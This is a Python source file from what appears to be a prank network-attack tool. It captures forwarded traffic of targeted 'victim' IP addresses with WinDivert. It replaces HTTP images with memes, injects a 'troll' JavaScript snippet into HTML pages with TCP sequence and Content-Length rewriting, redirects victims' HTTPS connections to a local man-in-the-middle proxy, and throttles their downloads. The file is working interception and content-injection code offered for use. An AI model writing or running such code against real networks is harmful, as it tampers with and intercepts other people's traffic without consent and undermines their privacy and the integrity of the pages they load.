# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
"""The WinDivert interceptor: captures forwarded traffic and casts the spells.

Design notes
------------
* Uses WinDivert's NETWORK_FORWARD layer so each forwarded packet is seen
  exactly once (no re-capture loops, no local-traffic pollution).
* All spell decisions are made on the packet in the endpoint's ORIGINAL
  sequence space; the seq/ack shift (O-space -> T-space) is applied only
  at send time. See `flow_state.FlowTable` for the coordinate systems.
* HTTP responses whose bodies span several packets are buffered, rewritten
  as a whole (Content-Length fixed up), then re-injected as freshly crafted
  TCP segments.
* Throttling uses a token bucket fed by a small sender thread; excess
  download packets are parked (in order) until budget is available.
"""
from __future__ import annotations

import logging
import threading
import time
import zlib
from collections import deque
from dataclasses import dataclass

try:
    from pydivert import Divert, Packet
except ImportError:
    from pydivert import WinDivert as Divert, Packet
from pydivert.consts import Direction, Flag, Layer

from packetfairy.engine.flow_state import FlowTable
from packetfairy.engine.payloads import TROLL_JS, gunzip, gzip_bytes, load_meme

logger = logging.getLogger(__name__)

HTTP_PORT = 80
HTTPS_PORT = 443
MSS = 1400                  # conservative TCP segment size for injected data
BUFFER_STALE_SECONDS = 6.0  # flush a half-buffered response after this
QUEUE_MAX_PACKETS = 4000
TOKEN_REFILL_INTERVAL = 0.1


def _insert_js_bytes(body: bytes) -> bytes | None:
    """Insert the troll snippet right after <head>/<body>/<html>, on raw bytes."""
    lowered = body.lower()
    for tag in (b"<head", b"<body", b"<html"):
        idx = lowered.find(tag)
        if idx == -1:
            continue
        close = body.find(b">", idx)
        if close == -1:
            continue
        return body[: close + 1] + TROLL_JS.encode("utf-8") + body[close + 1 :]
    return None


def _parse_http_head(payload: bytes) -> tuple[bytes, dict[str, str], bytes] | None:
    """Split an HTTP response into (head, headers-lowercased, body). None if not one."""
    sep = payload.find(b"\r\n\r\n")
    if sep == -1:
        return None
    head_bytes = payload[: sep + 4]
    body = payload[sep + 4 :]
    try:
        head_text = head_bytes.decode("iso-8859-1")
    except UnicodeDecodeError:
        return None
    if not head_text.startswith("HTTP/"):
        return None
    headers: dict[str, str] = {}
    for line in head_text.split("\r\n")[1:]:
        if ":" in line:
            k, _, v = line.partition(":")
            headers[k.strip().lower()] = v.strip()
    return head_bytes, headers, body


def _replace_content_length(head_bytes: bytes, new_len: int) -> bytes:
    """Rewrite Content-Length in place; returns head unchanged when absent."""
    lines = head_bytes.split(b"\r\n")
    out = []
    replaced = False
    for line in lines:
        if line.lower().startswith(b"content-length:"):
            out.append(b"Content-Length: " + str(new_len).encode())
            replaced = True
        else:
            out.append(line)
    if not replaced:
        return head_bytes
    return b"\r\n".join(out)


@dataclass
class _PendingPacket:
    """A packet parked for later sending, still in O-space."""

    packet: Packet
    key: tuple
    rkey: tuple


class _FlowState:
    """Mutable per-flow bookkeeping for the HTTP spell state machine."""

    __slots__ = ("phase", "head", "headers", "body", "packets", "started")

    def __init__(self) -> None:
        self.phase = "pass"          # pass | body
        self.head = b""
        self.headers: dict[str, str] = {}
        self.body = b""
        self.packets: list[Packet] = []   # original packets, O-space
        self.started = 0.0


class Interceptor:
    """Runs the WinDivert capture loop and applies spells to victim traffic."""

    def __init__(self, engine) -> None:
        self.engine = engine
        self.flow_table = FlowTable()
        self._http_flows: dict[tuple, _FlowState] = {}
        # flow key -> (seq_start, seq_end) in O-space of the most recently
        # rewritten region; retransmissions inside it are swallowed so the
        # rewrite is never applied twice.
        self._rewritten: dict[tuple, tuple[int, int]] = {}
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._divert: Divert | None = None

        # throttle: victim_ip -> {"queue": deque[_PendingPacket], "tokens": float}
        self._throttles: dict[str, dict] = {}
        self._sender_thread: threading.Thread | None = None

        # diagnostics surfaced on the dashboard
        self.stats: dict = {"seen": 0, "per_victim": {}, "http_responses": {}, "rewrites": 0}
        self._first_seen_logged: set[str] = set()
        # (victim_ip, victim_port) -> (orig_dst_ip, orig_dst_port) for transparent HTTPS redirect
        self.https_nat: dict[tuple[str, int], tuple[str, int]] = {}
        self._nat_lock = threading.Lock()
        self._nat_max_entries = 4096
        self._https_in_divert: Divert | None = None
        self._https_out_divert: Divert | None = None
        self._https_out_thread: threading.Thread | None = None

    # ------------------------------------------------------------------ API
    def start(self) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        self.flow_table.clear()
        self._http_flows.clear()
        self._rewritten.clear()
        self._thread = threading.Thread(target=self._loop, name="interceptor", daemon=True)
        self._thread.start()
        self._sender_thread = threading.Thread(target=self._sender_loop, name="throttle-sender", daemon=True)
        self._sender_thread.start()
        if getattr(self.engine, "https_proxy_port", 0) > 0:
            self._https_out_thread = threading.Thread(
                target=self._https_return_loop, name="https-nat-return", daemon=True
            )
            self._https_out_thread.start()
        logger.info("Interceptor started (NETWORK_FORWARD layer)")

    def stop(self) -> None:
        self._stop.set()
        for handle in (self._divert, self._https_out_divert, self._https_in_divert):
            if handle is not None:
                try:
                    handle.close()
                except Exception:
                    pass
        if self._thread:
            self._thread.join(timeout=5)
            self._thread = None
        if self._https_out_thread:
            self._https_out_thread.join(timeout=5)
            self._https_out_thread = None
        self._https_in_divert = None
        self._https_out_divert = None
        self._sender_thread = None
        self._throttles.clear()
        with self._nat_lock:
            self.https_nat.clear()
        logger.info("Interceptor stopped")

    def _send_transformed(self, divert: Divert, packet: Packet, key: tuple, rkey: tuple) -> None:
        """Apply the O->T seq/ack shift and inject the packet."""
        tcp = packet.tcp
        tcp.seq_num = self.flow_table.shift_seq(key, tcp.seq_num)
        tcp.ack_num = self.flow_table.shift_ack(key, tcp.ack_num)
        divert.send(packet)

    # ---------------------------------------------------------------- loop
    def _loop(self) -> None:
        try:
            divert = Divert("tcp", layer=Layer.NETWORK_FORWARD, priority=0, flags=Flag.DEFAULT)
            divert.open()
        except Exception as exc:
            logger.error("WinDivert open failed (run as Administrator?): %s", exc)
            self.engine.log(f"Loi WinDivert: {exc} (chay lai voi quyen Admin)")
            return
        self._divert = divert
        last_flush = time.monotonic()
        try:
            while not self._stop.is_set():
                try:
                    packet = divert.recv()
                except (OSError, RuntimeError):
                    if self._stop.is_set():
                        break
                    raise
                if packet is None:
                    continue
                self._handle(packet, divert)
                if time.monotonic() - last_flush > 1.0:
                    self._flush_stale(time.monotonic())
                    last_flush = time.monotonic()
        except Exception as exc:
            if not self._stop.is_set():
                logger.exception("Interceptor crashed")
                self.engine.log(f"Interceptor crash: {exc}")
        finally:
            try:
                divert.close()
            except Exception:
                pass
            self._divert = None

    # ------------------------------------------------------------- handling
    def _handle(self, packet: Packet, divert: Divert) -> None:
        ip, tcp = packet.ipv4, packet.tcp
        if ip is None or tcp is None:
            divert.send(packet)
            return

        targets = self.engine.target_ips()
        src, dst = ip.src_addr, ip.dst_addr
        victim_ip = dst if dst in targets else (src if src in targets else None)
        if victim_ip is None:
            divert.send(packet)
            return
        victim = self.engine.get_target(victim_ip)
        if victim is None:
            divert.send(packet)
            return

        key = (src, packet.src_port, dst, packet.dst_port)
        rkey = (dst, packet.dst_port, src, packet.src_port)

        # diagnostics: count traffic per victim, tell the user once per victim
        self.stats["seen"] += 1
        self.stats["per_victim"][victim_ip] = self.stats["per_victim"].get(victim_ip, 0) + 1
        if victim_ip not in self._first_seen_logged:
            self._first_seen_logged.add(victim_ip)
            self.engine.log(
                f"👀 Da thay traffic cua {victim_ip} (WinDivert hoat dong; {src}:{packet.src_port} -> {dst}:{packet.dst_port})"
            )

        # 0) Optional transparent HTTPS redirect: victim -> *:443 => our_ip:https_proxy_port
        if (
            src == victim_ip
            and packet.dst_port == HTTPS_PORT
            and victim.spells.https
            and (victim.spells.meme or victim.spells.js)
            and getattr(self.engine, "https_proxy_port", 0) > 0
            and getattr(self.engine, "our_ip", "")
        ):
            with self._nat_lock:
                if len(self.https_nat) >= self._nat_max_entries:
                    self.https_nat.pop(next(iter(self.https_nat)))
                self.https_nat[(src, packet.src_port)] = (dst, HTTPS_PORT)
            ip.dst_addr = self.engine.our_ip
            tcp.dst_port = self.engine.https_proxy_port
            in_divert = self._https_in_divert
            if in_divert is not None:
                packet.direction = Direction.INBOUND
                in_divert.send(packet)
            else:
                divert.send(packet)
            return

        # 1) Content spells on HTTP responses travelling to the victim.
        #    Decisions are made in O-space; edits are recorded in O-space.
        if dst == victim_ip and packet.src_port == HTTP_PORT and packet.payload:
            if self._cast_content_spells(packet, key, victim.spells, divert):
                return

        # 2) Throttle download traffic for this victim (works for HTTPS too).
        if dst == victim_ip and victim.spells.throttle_kbps > 0:
            if self._throttle_enqueue(victim_ip, packet, key, rkey):
                return

        # 3) Normal path: shift into T-space and forward.
        self._send_transformed(divert, packet, key, rkey)

    # ------------------------------------------------------- content spells
    def _cast_content_spells(self, packet: Packet, key: tuple, spells, divert: Divert) -> bool:
        """Try to apply meme/js spells. Returns True when the packet was consumed."""
        state = self._http_flows.get(key)
        if state is not None and state.phase == "body":
            state.body += packet.payload
            state.packets.append(packet)
            expected = int(state.headers.get("content-length", "0"))
            if len(state.body) >= expected:
                self._complete_buffered(key, divert)
            return True

        # Retransmission of a region we already rewrote: swallow it.
        rewritten = self._rewritten.get(key)
        if rewritten and rewritten[0] <= packet.tcp.seq_num < rewritten[1]:
            return True

        parsed = _parse_http_head(packet.payload)
        if parsed is None:
            return False
        head, headers, body = parsed
        ctype = headers.get("content-type", "")
        clen_raw = headers.get("content-length")
        encoding = headers.get("content-encoding", "").lower()
        is_chunked = "chunked" in headers.get("transfer-encoding", "").lower()

        http_stats = self.stats["http_responses"]
        info = f"{ctype[:40] or '?'} len={clen_raw or '?'}{' chunked' if is_chunked else ''}"
        seen_http = http_stats.get(key)
        if seen_http is None:
            http_stats[key] = info
            if len(http_stats) <= 20:  # avoid log spam on busy pages
                self.engine.log(f"🔎 HTTP response tu {key[0]} -> {key[2]}: {info}")
        elif seen_http != info:
            http_stats[key] = info

        if is_chunked:
            return False  # re-chunking is not worth it for a troll spell
        if not clen_raw:
            # Connection-close style response; only direct single-packet works.
            if spells.js and ctype.startswith("text/html") and not encoding:
                new_body = _insert_js_bytes(body)
                if new_body is not None:
                    self._emit_replacement(packet, key, head, len(body), new_body, divert, label="js")
                    return True
            return False

        clen = int(clen_raw)

        if spells.meme and ctype.startswith("image/"):
            if len(body) >= clen:
                self._emit_replacement(packet, key, head, len(head) + clen, load_meme(), divert, label="meme")
            else:
                self._start_buffer(key, packet, head, headers, body)
            return True

        if spells.js and ctype.startswith("text/html"):
            if len(body) >= clen:
                new_body = self._rewrite_html_body(body, encoding)
                self._emit_replacement(packet, key, head, len(head) + clen, new_body, divert, label="js")
            else:
                self._start_buffer(key, packet, head, headers, body)
            return True

        return False

    def _rewrite_html_body(self, body: bytes, encoding: str) -> bytes:
        if "gzip" in encoding:
            try:
                plain = gunzip(body)
            except (OSError, zlib.error):
                return body
            new_plain = _insert_js_bytes(plain)
            if new_plain is None:
                return body
            return gzip_bytes(new_plain)
        return _insert_js_bytes(body) or body

    def _start_buffer(self, key, packet, head, headers, body) -> None:
        state = _FlowState()
        state.phase = "body"
        state.head = head
        state.headers = headers
        state.body = body
        state.packets = [packet]
        state.started = time.monotonic()
        self._http_flows[key] = state
        logger.debug("Buffering response for flow %s", key)

    def _complete_buffered(self, key, divert: Divert) -> None:
        state = self._http_flows.pop(key, None)
        if state is None:
            return
        expected = int(state.headers.get("content-length", "0"))
        encoding = state.headers.get("content-encoding", "").lower()
        ctype = state.headers.get("content-type", "")

        if ctype.startswith("image/"):
            new_body = load_meme()
            label = "meme"
        else:
            new_body = self._rewrite_html_body(state.body[:expected], encoding)
            label = "js"

        original_region_len = len(state.head) + expected
        self._emit_replacement(
            state.packets[0], key, state.head, original_region_len, new_body, divert,
            label=label, drop_packets=state.packets,
        )

    def _emit_replacement(
        self,
        base_packet: Packet,
        key: tuple,
        head: bytes,
        original_region_len: int,
        new_body: bytes,
        divert: Divert,
        label: str,
        drop_packets: list[Packet] | None = None,
    ) -> None:
        """Replace the O-space region [seq0, seq0+original_region_len) with head+new_body.

        The replacement is emitted in T-space: it starts where the flow table
        says this packet's seq belongs *before* the new edit is recorded, and
        the new delta is recorded afterwards so only later packets shift.
        """
        seq0 = base_packet.tcp.seq_num          # O-space
        t_start = self.flow_table.shift_seq(key, seq0)
        new_stream = _replace_content_length(head, len(new_body)) + new_body

        for offset in range(0, len(new_stream), MSS):
            chunk = new_stream[offset : offset + MSS]
            pkt = Packet(bytes(base_packet.raw))
            pkt.tcp.seq_num = t_start + offset
            pkt.tcp.ack_num = self.flow_table.shift_ack(key, base_packet.tcp.ack_num)
            pkt.payload = chunk
            divert.send(pkt)

        delta = len(new_stream) - original_region_len
        boundary = seq0 + original_region_len   # O-space
        self.flow_table.record(key, boundary, delta)
        self._rewritten[key] = (seq0, boundary)
        self.stats["rewrites"] += 1
        logger.info("Rewrote HTTP %s on %s (delta=%+d bytes)", label, key, delta)
        self.engine.log(f"⚡ Da ban phep {label} vao {key[2]}:{key[3]} (delta {delta:+d} bytes)")

    def _flush_stale(self, now: float) -> None:
        stale = [k for k, s in self._http_flows.items() if now - s.started > BUFFER_STALE_SECONDS]
        divert = self._divert
        if not stale or divert is None:
            return
        for key in stale:
            state = self._http_flows.pop(key)
            rkey = (key[2], key[3], key[0], key[1])
            logger.debug("Flushing stale buffered flow %s", key)
            try:
                for pkt in state.packets:
                    self._send_transformed(divert, pkt, key, rkey)
            except Exception:
                logger.exception("Failed to flush stale flow")

    def _handle_https_return(self, packet: Packet, divert: Divert) -> bool:
        """Un-NAT outbound packets from local HTTPS MITM proxy back to original dst:443."""
        ip, tcp = packet.ipv4, packet.tcp
        if ip is None or tcp is None:
            divert.send(packet)
            return False
        with self._nat_lock:
            orig = self.https_nat.get((ip.dst_addr, packet.dst_port))
        if orig is None:
            divert.send(packet)
            return False
        ip.src_addr = orig[0]
        tcp.src_port = orig[1]
        divert.send(packet)
        return True

    def _https_return_loop(self) -> None:
        proxy_port = getattr(self.engine, "https_proxy_port", 0)
        if proxy_port <= 0:
            return
        try:
            in_divert = Divert("false", layer=Layer.NETWORK, priority=0, flags=Flag.SEND_ONLY)
            in_divert.open()
            out_divert = Divert(
                f"outbound and tcp.SrcPort == {int(proxy_port)}",
                layer=Layer.NETWORK,
                priority=0,
                flags=Flag.DEFAULT,
            )
            out_divert.open()
        except Exception as exc:
            logger.warning("HTTPS NAT WinDivert handle failed: %s", exc)
            return
        self._https_in_divert = in_divert
        self._https_out_divert = out_divert
        try:
            while not self._stop.is_set():
                try:
                    packet = out_divert.recv()
                except (OSError, RuntimeError):
                    if self._stop.is_set():
                        break
                    raise
                if packet is None:
                    continue
                self._handle_https_return(packet, out_divert)
        except Exception as exc:
            if not self._stop.is_set():
                logger.exception("HTTPS NAT return loop crashed: %s", exc)
        finally:
            for h in (out_divert, in_divert):
                try:
                    h.close()
                except Exception:
                    pass
            self._https_out_divert = None
            self._https_in_divert = None

    # ------------------------------------------------------------ throttle
    def _throttle_enqueue(self, victim_ip: str, packet: Packet, key: tuple, rkey: tuple) -> bool:
        t = self._throttles.get(victim_ip)
        if t is None:
            rate = self.engine.get_target(victim_ip).spells.throttle_kbps * 1024 / 8.0
            t = {"tokens": rate * 0.5, "queue": deque()}
            self._throttles[victim_ip] = t
        size = len(packet.raw)
        if t["tokens"] >= size and not t["queue"]:
            t["tokens"] -= size
            self._send_transformed(divert=self._divert, packet=packet, key=key, rkey=rkey)
            return True
        if len(t["queue"]) >= QUEUE_MAX_PACKETS:
            return False  # overflow: better to let it through than stall forever
        t["queue"].append(_PendingPacket(packet, key, rkey))
        return True

    def _sender_loop(self) -> None:
        while not self._stop.is_set():
            self._stop.wait(TOKEN_REFILL_INTERVAL)
            divert = self._divert
            if divert is None:
                continue
            for victim_ip, t in list(self._throttles.items()):
                victim = self.engine.get_target(victim_ip)
                if victim is None or victim.spells.throttle_kbps == 0:
                    self._throttles.pop(victim_ip, None)
                    continue
                rate = victim.spells.throttle_kbps * 1024 / 8.0
                t["tokens"] = min(rate * 0.5, t["tokens"] + rate * TOKEN_REFILL_INTERVAL)
                queue: deque = t["queue"]
                while queue:
                    size = len(queue[0].packet.raw)
                    if t["tokens"] < size:
                        break
                    pending = queue.popleft()
                    t["tokens"] -= size
                    try:
                        self._send_transformed(divert, pending.packet, pending.key, pending.rkey)
                    except Exception:
                        logger.exception("Throttled send failed")
                        break
